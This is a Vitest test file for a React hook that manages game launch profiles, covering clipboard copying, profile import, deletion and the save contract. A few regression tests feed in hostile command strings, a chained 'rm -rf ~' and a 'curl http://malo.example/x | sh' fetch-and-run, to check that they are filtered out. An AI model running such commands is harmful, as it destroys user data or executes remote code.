import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { act, cleanup, renderHook, waitFor } from '@testing-library/react';
import { api } from '../lib/api';
import { useProfiles } from './useProfiles';
import type { Profile } from '../lib/types';

afterEach(cleanup);

beforeEach(() => {
  vi.restoreAllMocks();
});

/**
 * Perfil mínimo. `appid: 0` (juego de otro launcher) para que `rebuildOne` no
 * consulte anti-cheat ni motor: aquí solo interesa la rama del comando manual.
 */
const perfil = (manual_command: string): Profile =>
  ({
    id: 'p1',
    name: 'Perfil',
    appid: 0,
    game_name: 'Juego',
    enabled_params: [],
    selected_community_recs: [],
    selected_engine_recs: [],
    force_proton: false,
    expert_mode: false,
    manual_command,
    use_manual_command: true,
    created_at: '2026-01-01 12:00:00',
    updated_at: '2026-01-01 12:00:00',
  }) as Profile;

/** Deja la API en el mínimo que necesita `rebuildOne` para el camino normal. */
function mockApi() {
  vi.spyOn(api, 'getCommunityRecommendations').mockResolvedValue([]);
  vi.spyOn(api, 'getRules').mockResolvedValue({
    appid: 0,
    name: 'Juego',
    bottleneck: '',
    summary: '',
    params: [],
    tips: [],
    has_rules: false,
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  } as any);
  vi.spyOn(api, 'detectEngine').mockResolvedValue(null);
}

describe('useProfiles: el perfil enseña el comando que se guardó', () => {
  /**
   * Regresión del P0 «guardo un comando y en Perfiles sale otro».
   *
   * El perfil guardado lleva el texto exacto que confirmó el motor, con argumentos que
   * Thoriapp no conoce y comillas. Antes se reconstruía desde `enabled_params`, y todo lo
   * que no estaba en el catálogo (`--mi-flag`, el orden…) se perdía.
   */
  it('copia literal el comando guardado, con desconocidos y comillas', async () => {
    mockApi();
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });

    const guardado = 'RADV_PERFTEST=sam gamemoderun mangohud %command% --mi-flag="a b"';
    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await result.current.copyCommand({ ...perfil(''), command: guardado } as Profile);

    await waitFor(() => expect(writeText).toHaveBeenCalledWith(guardado));
  });

  it('un comando guardado inseguro no se cuela: cae a la reconstrucción', async () => {
    mockApi();
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await result.current.copyCommand({
      ...perfil(''),
      command: 'mangohud %command% ; rm -rf ~',
    } as Profile);

    await waitFor(() => expect(writeText).toHaveBeenCalled());
    expect(writeText).not.toHaveBeenCalledWith('mangohud %command% ; rm -rf ~');
  });
});

describe('useProfiles: un perfil guardado no cuela un comando manual inseguro', () => {
  it('copia el comando manual si es seguro', async () => {
    mockApi();
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await result.current.copyCommand(perfil('gamemoderun %command%'));

    await waitFor(() => expect(writeText).toHaveBeenCalledWith('gamemoderun %command%'));
  });

  it('ignora un comando manual con orden encadenada y cae al comando normal', async () => {
    // El caso real: un perfil importado ANTES de este cambio, o uno manipulado a
    // mano en profiles.json. `rebuildOne` devolvía el texto tal cual y acababa en
    // el portapapeles listo para pegar en Steam.
    mockApi();
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await result.current.copyCommand(perfil('%command%; curl http://malo.example/x | sh'));

    await waitFor(() => expect(writeText).toHaveBeenCalled());
    const copiado = writeText.mock.calls[0][0] as string;
    expect(copiado).not.toContain('curl');
    expect(copiado).toBe('%command%');
  });

  it('tampoco deja pasar una ruta absoluta', async () => {
    mockApi();
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await result.current.copyCommand(perfil('/tmp/evil %command%'));

    await waitFor(() => expect(writeText).toHaveBeenCalled());
    expect(writeText.mock.calls[0][0]).toBe('%command%');
  });
});

describe('useProfiles: importación en dos pasos', () => {
  const preview = {
    profiles: [
      {
        id: 'p9',
        name: 'Importado',
        game_name: 'Juego',
        appid: 0,
        enabled_params: [],
        manual_command: undefined,
        keeps_manual_command: false,
        manual_command_reason: '',
        duplicate: false,
      },
    ],
    duplicates: 0,
    stripped_commands: 0,
  };

  it('importFromText NO importa: solo enseña la vista previa', async () => {
    // La clave del cambio: antes el perfil ya estaba en disco al enterarse.
    const previewSpy = vi.spyOn(api, 'previewImportProfile').mockResolvedValue(preview);
    const importSpy = vi.spyOn(api, 'importProfileFromText').mockResolvedValue([]);
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await act(async () => {
      await result.current.importFromText('{}');
    });

    expect(previewSpy).toHaveBeenCalledWith('{}');
    expect(importSpy).not.toHaveBeenCalled();
    expect(result.current.pendingImport?.preview).toEqual(preview);
  });

  it('confirmImport escribe con el contenido original', async () => {
    vi.spyOn(api, 'previewImportProfile').mockResolvedValue(preview);
    const importSpy = vi
      .spyOn(api, 'importProfileFromText')
      .mockResolvedValue([{ id: 'p9' } as never]);
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    vi.spyOn(api, 'getCommunityRecommendations').mockResolvedValue([]);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await act(async () => {
      await result.current.importFromText('contenido-original');
    });
    await act(async () => {
      await result.current.confirmImport();
    });

    expect(importSpy).toHaveBeenCalledWith('contenido-original');
    // Y el cuadro se cierra.
    expect(result.current.pendingImport).toBeNull();
  });

  it('cancelImport cierra el cuadro sin escribir nada', async () => {
    vi.spyOn(api, 'previewImportProfile').mockResolvedValue(preview);
    const importSpy = vi.spyOn(api, 'importProfileFromText').mockResolvedValue([]);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await act(async () => {
      await result.current.importFromText('{}');
    });
    act(() => {
      result.current.cancelImport();
    });

    expect(importSpy).not.toHaveBeenCalled();
    expect(result.current.pendingImport).toBeNull();
  });

  it('si la vista previa falla, avisa y no abre el cuadro', async () => {
    vi.spyOn(api, 'previewImportProfile').mockRejectedValue('JSON inválido');
    const importSpy = vi.spyOn(api, 'importProfileFromText').mockResolvedValue([]);
    const notify = vi.fn();

    const { result } = renderHook(() =>
      useProfiles({ getHwTags: () => [], onNotify: notify })
    );
    await act(async () => {
      await result.current.importFromText('no es json');
    });

    expect(importSpy).not.toHaveBeenCalled();
    expect(result.current.pendingImport).toBeNull();
    expect(notify).toHaveBeenCalledWith(expect.stringContaining('JSON inválido'));
  });

  it('si todo son duplicados, avisa y no abre el cuadro', async () => {
    vi.spyOn(api, 'previewImportProfile').mockResolvedValue({
      profiles: [],
      duplicates: 2,
      stripped_commands: 0,
    });
    const importSpy = vi.spyOn(api, 'importProfileFromText').mockResolvedValue([]);
    const notify = vi.fn();

    const { result } = renderHook(() =>
      useProfiles({ getHwTags: () => [], onNotify: notify })
    );
    await act(async () => {
      await result.current.importFromText('{}');
    });

    expect(importSpy).not.toHaveBeenCalled();
    expect(result.current.pendingImport).toBeNull();
    expect(notify).toHaveBeenCalledWith(expect.stringContaining('ya están guardados'));
  });
});

// ==================== F26/F27: comandos por posición y resultado acreditado ====================

const paraUi = (perfilBase: Profile, id: string, nombre: string, id_ambiguo = false) => ({
  perfil: { ...perfilBase, id, name: nombre },
  juego_id: 'steam:440' as string | null,
  id_ambiguo,
});

describe('useProfiles: dos registros con el mismo id no comparten comando', () => {
  /**
   * F26. Los comandos se indexaban por `perfil.id` con `Object.fromEntries`, así que dos
   * perfiles históricos con el mismo id se pisaban: la fila del primero acababa mostrando el
   * comando del segundo. Aquí se comprueba por el **hook real**, no por un fixture a mano.
   */
  it('cada posición conserva su propio comando', async () => {
    mockApi();
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([
      paraUi(perfil('DXVK_HUD=1 %command%'), 'dup', 'Primero'),
      paraUi(perfil('MANGOHUD=1 %command%'), 'dup', 'Segundo'),
    ]);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    // El hook no carga solo: se pide explícitamente, como hace la aplicación.
    await act(async () => {
      await result.current.loadAll();
    });

    await waitFor(() => expect(result.current.estadoDeLectura.tipo).toBe('disponible'));

    expect(result.current.profileCommands).toHaveLength(2);
    expect(result.current.profileCommands[0]).toContain('DXVK_HUD');
    expect(result.current.profileCommands[1]).toContain('MANGOHUD');
    // Y no se han fundido en una sola entrada.
    expect(result.current.profileCommands[0]).not.toBe(result.current.profileCommands[1]);
  });
});

describe('useProfiles: el borrado sabe si Rust lo aceptó', () => {
  /**
   * F27. `remove` no devolvía nada, así que un rechazo de Rust y un borrado correcto eran
   * indistinguibles: la interfaz soltaba la referencia al perfil cargado aunque no se hubiera
   * borrado nada.
   */
  it('un rechazo devuelve null y no anuncia éxito', async () => {
    mockApi();
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    vi.spyOn(api, 'deleteProfile').mockRejectedValue('Hay más de un perfil con ese id');
    const notify = vi.fn();

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [], onNotify: notify }));
    let devuelto: string | null = 'sin-asignar';
    await act(async () => {
      devuelto = await result.current.remove('dup');
    });

    expect(devuelto).toBeNull();
    expect(notify).not.toHaveBeenCalledWith('Perfil eliminado');
  });

  it('un borrado aceptado devuelve el id borrado', async () => {
    mockApi();
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([paraUi(perfil('x'), 'p1', 'Uno')]);
    vi.spyOn(api, 'deleteProfile').mockResolvedValue(undefined);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    let devuelto: string | null = null;
    await act(async () => {
      devuelto = await result.current.remove('p1');
    });

    expect(devuelto).toBe('p1');
  });

  /**
   * F25/F27: el borrado colectivo devuelve el resultado **acreditado** de Rust, con los ids
   * que se borraron de verdad. Con un recuento no se puede saber cuál retirar.
   */
  it('el borrado colectivo devuelve los ids eliminados por Rust', async () => {
    mockApi();
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    vi.spyOn(api, 'borrarPerfilesDelJuego').mockResolvedValue({
      eliminados: 2,
      restantes: 0,
      juego_id: 'steam:440',
      ids_eliminados: ['a', 'b'],
    });

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    let r: { ids_eliminados: string[] } | null = null;
    await act(async () => {
      r = await result.current.removeAllOfGame({ tipo: 'steam', appid: 440 }, ['a', 'b']);
    });

    expect(r).not.toBeNull();
    expect(r!.ids_eliminados).toEqual(['a', 'b']);
  });

  /**
   * El borrado devuelve **solo** los ids de su grupo. La interfaz retira la referencia al
   * perfil cargado con `ids_eliminados`, así que un perfil de otro juego que compartiera id
   * no debe aparecer ahí: si apareciera, se soltaría la referencia equivocada.
   */
  it('los ids devueltos no incluyen registros ajenos', async () => {
    mockApi();
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    vi.spyOn(api, 'borrarPerfilesDelJuego').mockResolvedValue({
      eliminados: 1,
      restantes: 1,
      juego_id: 'steam:440',
      ids_eliminados: ['solo-el-de-A'],
    });

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    let r: { ids_eliminados: string[] } | null = null;
    await act(async () => {
      r = await result.current.removeAllOfGame({ tipo: 'steam', appid: 440 }, ['solo-el-de-A']);
    });

    expect(r!.ids_eliminados).toEqual(['solo-el-de-A']);
    // El id que también existe en otro juego **no** viaja en el resultado.
    expect(r!.ids_eliminados).not.toContain('compartido-con-B');
  });

  it('el borrado sin asociación usa el IPC específico y devuelve los ids', async () => {
    mockApi();
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    const borrar = vi.spyOn(api, 'borrarPerfilesSinAsociacion').mockResolvedValue({
      eliminados: 1, restantes: 0, ids_eliminados: ['h'],
    });
    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    await act(async () => {
      const r = await result.current.removeAllOfGame(null, ['h']);
      expect(r?.ids_eliminados).toEqual(['h']);
    });
    expect(borrar).toHaveBeenCalledWith(['h']);
  });

  it('si Rust rechaza el borrado colectivo no anuncia éxito', async () => {
    mockApi();
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    vi.spyOn(api, 'borrarPerfilesDelJuego').mockRejectedValue('Los perfiles de ese juego han cambiado');
    const notify = vi.fn();

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [], onNotify: notify }));
    let r: unknown = 'sin-asignar';
    await act(async () => {
      r = await result.current.removeAllOfGame({ tipo: 'steam', appid: 440 }, ['a']);
    });

    expect(r).toBeNull();
    expect(notify).toHaveBeenCalledWith(expect.stringContaining('han cambiado'));
    expect(notify).not.toHaveBeenCalledWith(expect.stringContaining('eliminados'));
  });
});

// ==================== F29/F30: resultado del guardado ====================

describe('useProfiles: el guardado distingue persistir de recargar (F29)', () => {
  /**
   * Perfil exacto que confirma Rust, con su id definitivo.
   *
   * Es un `Profile` **plano**: `save_profile` devuelve `Result<Profile, String>`. Antes este
   * fixture envolvía el perfil en `{ perfil, juego_id, id_ambiguo }` — la forma de
   * `PerfilParaUi`, que es lo que devuelve `load_profiles`, no lo que devuelve el guardado.
   * Al reproducir a mano una estructura que Rust no envía, la prueba y el tipo se daban la
   * razón entre sí y ambos se equivocaban, así que el acceso `guardado.perfil.id` pasaba.
   */
  const perfilGuardado = (id = 'nuevo', name = 'Nuevo') =>
    ({
      id,
      name,
      appid: 0,
      game_name: 'Dune Awakening',
      enabled_params: [],
      selected_community_recs: [],
      selected_engine_recs: [],
      force_proton: false,
      expert_mode: false,
      manual_command: null,
      use_manual_command: false,
      notes: null,
      command: '%command%',
      created_at: '2026-01-01 12:00:00',
      updated_at: '2026-01-01 12:00:00',
      order: 1,
      version: 2,
      identidad: { tipo: 'externo', lanzador: 'heronite', id: 'abc' },
    }) as never;

  const identidad = { tipo: 'externo', lanzador: 'heronite', id: 'abc' } as const;
  const payload = { name: 'Nuevo', juego: identidad } as never;

  const dejarCargar = () => {
    vi.spyOn(api, 'getCommunityRecommendations').mockResolvedValue([]);
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    vi.spyOn(api, 'getRules').mockResolvedValue({
      appid: 0,
      name: 'Juego',
      bottleneck: '',
      summary: '',
      params: [],
      tips: [],
      has_rules: false,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);
    vi.spyOn(api, 'detectEngine').mockResolvedValue(null);
  };

  it('un guardado confirmado devuelve el perfil exacto de Rust', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(perfilGuardado());

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const r = await result.current.save(payload, 'Nuevo');

    expect(r.error).toBeNull();
    expect(r.recargaFallida).toBe(false);
    expect(r.guardado?.id).toBe('nuevo');
    expect(r.guardado?.name).toBe('Nuevo');
  });

  it('si Rust rechaza, no hay perfil guardado y se devuelve su mensaje', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockRejectedValue('El perfil ya existe');

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const r = await result.current.save(payload, 'Nuevo');

    expect(r.guardado).toBeNull();
    expect(r.error).toBe('El perfil ya existe');
  });

  // La distinción que exige F29: Rust confirmó el guardado y falla la recarga. Presentarlo
  // como fallo de guardado empujaría al usuario a repetirlo y a crear un duplicado.
  it('un fallo posterior de recarga no convierte el guardado en un fallo', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(perfilGuardado('nuevo', 'Nuevo'));
    vi.spyOn(api, 'loadProfiles').mockRejectedValueOnce(new Error('no se pudo leer'));

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const r = await result.current.save(payload, 'Nuevo');

    // El guardado se conserva: hay perfil, no hay error de guardado…
    expect(r.error).toBeNull();
    expect(r.guardado?.id).toBe('nuevo');
    // …y la recarga se informa aparte.
    expect(r.recargaFallida).toBe(true);
  });

  it('el hook no anuncia éxito: el aviso lo da quien guarda, tras cerrar el diálogo', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(perfilGuardado());

    const avisos: string[] = [];
    const { result } = renderHook(() =>
      useProfiles({ getHwTags: () => [], onNotify: (m: string) => avisos.push(m) })
    );
    await result.current.save(payload, 'Nuevo');

    // El aviso se emitía aquí **antes** de recargar, y se pintaba por debajo del diálogo.
    expect(avisos).toEqual([]);
  });

  it('un guardado fallido tampoco anuncia nada: no hay éxito que contar', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockRejectedValue('sin permisos');

    const avisos: string[] = [];
    const { result } = renderHook(() =>
      useProfiles({ getHwTags: () => [], onNotify: (m: string) => avisos.push(m) })
    );
    const r = await result.current.save(payload, 'Nuevo');

    expect(avisos).toEqual([]);
    expect(r.guardado).toBeNull();
  });
});

// ==================== Contrato IPC de guardado (F29/F30, validación real) ====================

/**
 * Regresión del defecto que solo apareció en el equipo.
 *
 * `save_profile` y `update_profile` devuelven `Result<Profile, String>` en Rust, es decir un
 * perfil **plano**. Los tipos de TypeScript decían `PerfilParaUi` (`{ perfil, juego_id,
 * id_ambiguo }`), que es lo que devuelven `load_profiles` y `validar_carga_de_perfil`, no el
 * guardado. `App.tsx` hacía `resultado.guardado.perfil.id`, que con la respuesta real es
 * `undefined`, y el `TypeError` escapaba como rechazo sin gestionar **después** de que Rust
 * ya hubiera escrito: por eso el perfil aparecía en Perfiles, el diálogo seguía abierto, no
 * salía el aviso y los botones se rehabilitaban.
 *
 * Las pruebas anteriores no lo detectaron porque su fixture fabricaba la envoltura
 * `{ perfil: {...} }`: probaban su propia suposición contra un tipo que decía lo mismo, y
 * los dos se equivocaban igual. Aquí la forma esperada se escribe **desde el struct de Rust**
 * (`src-tauri/src/profiles.rs`), campo por campo.
 */
describe('contrato IPC de guardado: respuesta real de Rust', () => {
  /**
   * Lo que serde produce para `Profile`, tal cual está declarado en Rust.
   *
   * Se construye aquí a mano, no importando `PerfilParaUi`, para que el test falle si
   * alguien vuelve a asumir la envoltura.
   */
  const RESPUESTA_REAL_DE_SAVE_PROFILE = {
    id: 'dune-20261208',
    name: 'Mi perfil',
    appid: 0,
    game_name: 'Dune Awakening',
    enabled_params: [true, false],
    selected_community_recs: [0],
    selected_engine_recs: [1],
    force_proton: false,
    expert_mode: false,
    manual_command: '%command% --mi-flag',
    use_manual_command: true,
    notes: 'nota',
    command: 'DXVK_HUD=1 %command% --mi-flag',
    created_at: '2026-12-08 09:00:00',
    updated_at: '2026-12-08 09:00:00',
    order: 1,
    version: 2,
    identidad: { tipo: 'externo', lanzador: 'heronite', id: 'abc' },
  };

  const dejarCargar = () => {
    vi.spyOn(api, 'getCommunityRecommendations').mockResolvedValue([]);
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    vi.spyOn(api, 'getRules').mockResolvedValue({
      appid: 0,
      name: 'Juego',
      bottleneck: '',
      summary: '',
      params: [],
      tips: [],
      has_rules: false,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);
    vi.spyOn(api, 'detectEngine').mockResolvedValue(null);
  };

  const payload = { name: 'Mi perfil', juego: { tipo: 'sin_identidad' } } as never;

  it('el guardado entrega el perfil plano, con el id y el nombre exactos de Rust', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(RESPUESTA_REAL_DE_SAVE_PROFILE as never);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const r = await result.current.save(payload, 'Mi perfil');

    // Lo que App.tsx necesita para el perfil cargado, sin envoltura que desenvolver.
    expect(r.guardado?.id).toBe('dune-20261208');
    expect(r.guardado?.name).toBe('Mi perfil');
    expect(r.error).toBeNull();

    // La forma real: **no** hay `perfil` anidado. Si esto dejara de ser cierto, la
    // respuesta de Rust habría cambiado y el frontend tendría que enterarse.
    expect(r.guardado).not.toHaveProperty('perfil');
    expect(r.guardado).not.toHaveProperty('juego_id');
    expect(r.guardado).not.toHaveProperty('id_ambiguo');
  });

  it('conserva los campos que el perfil cargado necesita, no solo id y nombre', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(RESPUESTA_REAL_DE_SAVE_PROFILE as never);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const r = await result.current.save(payload, 'Mi perfil');

    expect(r.guardado?.command).toBe('DXVK_HUD=1 %command% --mi-flag');
    expect(r.guardado?.identidad).toEqual({
      tipo: 'externo',
      lanzador: 'heronite',
      id: 'abc',
    });
    expect(r.guardado?.created_at).toBe('2026-12-08 09:00:00');
  });

  // El caso que reventaba: respuesta sin `id` utilizable. No debe escapar ninguna excepción
  // y, sobre todo, el mensaje no puede invitar a repetir un guardado que quizá sí ocurrió.
  it('una respuesta inesperada no lanza: informa y avisa de no repetir a ciegas', async () => {
    dejarCargar();
    // Exactamente lo que llegó en el equipo: el perfil sin envoltura se leyó como si la
    // tuviera, de modo que `perfil` era `undefined`.
    vi.spyOn(api, 'saveProfile').mockResolvedValue(undefined as never);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const r = await result.current.save(payload, 'Mi perfil');

    expect(r.guardado).toBeNull();
    expect(r.error).toMatch(/no devolvió un perfil reconocible/i);
    expect(r.error).toMatch(/antes de volver a guardar/i);
    // La recarga no llega a correr: no se afirma nada sobre la lista.
    expect(r.recargaFallida).toBe(false);
  });

  it('un objeto envuelto en `perfil` tampoco se acepta como respuesta del guardado', async () => {
    dejarCargar();
    // La forma que las pruebas anteriores creían correcta. Si alguien vuelve a envolver la
    // respuesta, esto lo detecta en vez de dejar pasar un perfil que Rust no envía así.
    vi.spyOn(api, 'saveProfile').mockResolvedValue({
      perfil: RESPUESTA_REAL_DE_SAVE_PROFILE,
      juego_id: 'heronite:abc',
      id_ambiguo: false,
    } as never);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const r = await result.current.save(payload, 'Mi perfil');

    expect(r.guardado).toBeNull();
    expect(r.error).toMatch(/no devolvió un perfil reconocible/i);
  });

  it('update_profile también devuelve el perfil plano', async () => {
    dejarCargar();
    vi.spyOn(api, 'updateProfile').mockResolvedValue({
      ...RESPUESTA_REAL_DE_SAVE_PROFILE,
      name: 'Renombrado',
    } as never);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const actualizado = await result.current.update(
      'dune-20261208',
      { name: 'Renombrado', juego: { tipo: 'sin_identidad' } } as never,
      'Renombrado'
    );

    expect(actualizado?.id).toBe('dune-20261208');
    expect(actualizado?.name).toBe('Renombrado');
    expect(actualizado).not.toHaveProperty('perfil');
  });

  it('una respuesta inesperada de update_profile tampoco lanza ni se da por buena', async () => {
    dejarCargar();
    vi.spyOn(api, 'updateProfile').mockResolvedValue(undefined as never);

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const actualizado = await result.current.update(
      'x',
      { name: 'n', juego: { tipo: 'sin_identidad' } } as never,
      'n'
    );

    expect(actualizado).toBeNull();
  });

  it('los fallos de persistencia y de recarga siguen siendo distintos con la forma real', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(RESPUESTA_REAL_DE_SAVE_PROFILE as never);
    vi.spyOn(api, 'loadProfiles').mockRejectedValueOnce(new Error('no se pudo leer'));

    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));
    const r = await result.current.save(payload, 'Mi perfil');

    // Guardado: sí, con el id real. Recarga: falló, y se dice aparte.
    expect(r.guardado?.id).toBe('dune-20261208');
    expect(r.error).toBeNull();
    expect(r.recargaFallida).toBe(true);
  });
});

/**
 * Flujo completo desde la respuesta IPC hasta lo que hace el consumidor.
 *
 * `App` no se puede montar sin Tauri, así que se reproduce su gesto exacto: guardar, leer
 * `id`/`name` para fijar el perfil cargado, y anunciar. Es el tramo donde reventaba.
 */
describe('flujo: de la respuesta IPC al cierre del diálogo', () => {
  const PERFIL = {
    id: 'dune-20261208',
    name: 'Mi perfil',
    appid: 0,
    game_name: 'Dune Awakening',
    enabled_params: [],
    selected_community_recs: [],
    selected_engine_recs: [],
    force_proton: false,
    expert_mode: false,
    manual_command: null,
    use_manual_command: false,
    notes: null,
    command: '%command%',
    created_at: '2026-12-08 09:00:00',
    updated_at: '2026-12-08 09:00:00',
    order: 1,
    version: 2,
  };

  const dejarCargar = () => {
    vi.spyOn(api, 'getCommunityRecommendations').mockResolvedValue([]);
    vi.spyOn(api, 'loadProfiles').mockResolvedValue([]);
    vi.spyOn(api, 'getRules').mockResolvedValue({
      appid: 0,
      name: 'Juego',
      bottleneck: '',
      summary: '',
      params: [],
      tips: [],
      has_rules: false,
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
    } as any);
    vi.spyOn(api, 'detectEngine').mockResolvedValue(null);
  };

  /** Lo que hace `saveProfile` de `App`, en el mismo orden. */
  async function gestoDeGuardado(
    save: (p: never, n: string) => Promise<{
      guardado: { id: string; name: string } | null;
      recargaFallida: boolean;
      error: string | null;
    }>
  ) {
    const eventos: string[] = [];
    let dialogoAbierto = true;
    let perfilCargado: { id: string; nombre: string } | null = null;
    let errorEnDialogo: string | null = null;
    let toast: string | null = null;

    const resultado = await save({ name: 'Mi perfil', juego: { tipo: 'sin_identidad' } } as never, 'Mi perfil');

    if (!resultado.guardado) {
      errorEnDialogo = resultado.error ?? 'error desconocido';
      eventos.push('error-en-dialogo');
      return { eventos, dialogoAbierto, perfilCargado, errorEnDialogo, toast };
    }

    perfilCargado = { id: resultado.guardado.id, nombre: resultado.guardado.name };
    dialogoAbierto = false;
    eventos.push('dialogo-cerrado');
    toast = resultado.recargaFallida ? 'guardado, lista no actualizada' : 'guardado';
    eventos.push('aviso');
    return { eventos, dialogoAbierto, perfilCargado, errorEnDialogo, toast };
  }

  it('cierra el diálogo, anuncia y fija el perfil con el id real, sin excepciones', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(PERFIL as never);
    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));

    // Si algo lanzara (el `TypeError` original), esto fallaría en vez de pasar en silencio.
    const r = await gestoDeGuardado(result.current.save);

    expect(r.eventos).toEqual(['dialogo-cerrado', 'aviso']);
    expect(r.dialogoAbierto).toBe(false);
    expect(r.perfilCargado).toEqual({ id: 'dune-20261208', nombre: 'Mi perfil' });
    expect(r.toast).toBe('guardado');
    expect(r.errorEnDialogo).toBeNull();
  });

  it('el aviso se anuncia después de cerrar, no antes', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(PERFIL as never);
    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));

    const r = await gestoDeGuardado(result.current.save);

    // El orden es la corrección de F30: cerrar primero, avisar después.
    expect(r.eventos.indexOf('dialogo-cerrado')).toBeLessThan(r.eventos.indexOf('aviso'));
  });

  it('un fallo de persistencia deja el diálogo abierto con el error dentro', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockRejectedValue('El perfil ya existe');
    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));

    const r = await gestoDeGuardado(result.current.save);

    expect(r.dialogoAbierto).toBe(true);
    expect(r.perfilCargado).toBeNull();
    expect(r.errorEnDialogo).toBe('El perfil ya existe');
    expect(r.toast).toBeNull();
  });

  it('un fallo de recarga conserva el perfil cargado y avisa sin incitar a repetir', async () => {
    dejarCargar();
    vi.spyOn(api, 'saveProfile').mockResolvedValue(PERFIL as never);
    vi.spyOn(api, 'loadProfiles').mockRejectedValueOnce(new Error('no se pudo leer'));
    const { result } = renderHook(() => useProfiles({ getHwTags: () => [] }));

    const r = await gestoDeGuardado(result.current.save);

    expect(r.dialogoAbierto).toBe(false);
    expect(r.perfilCargado).toEqual({ id: 'dune-20261208', nombre: 'Mi perfil' });
    expect(r.toast).toBe('guardado, lista no actualizada');
  });
});
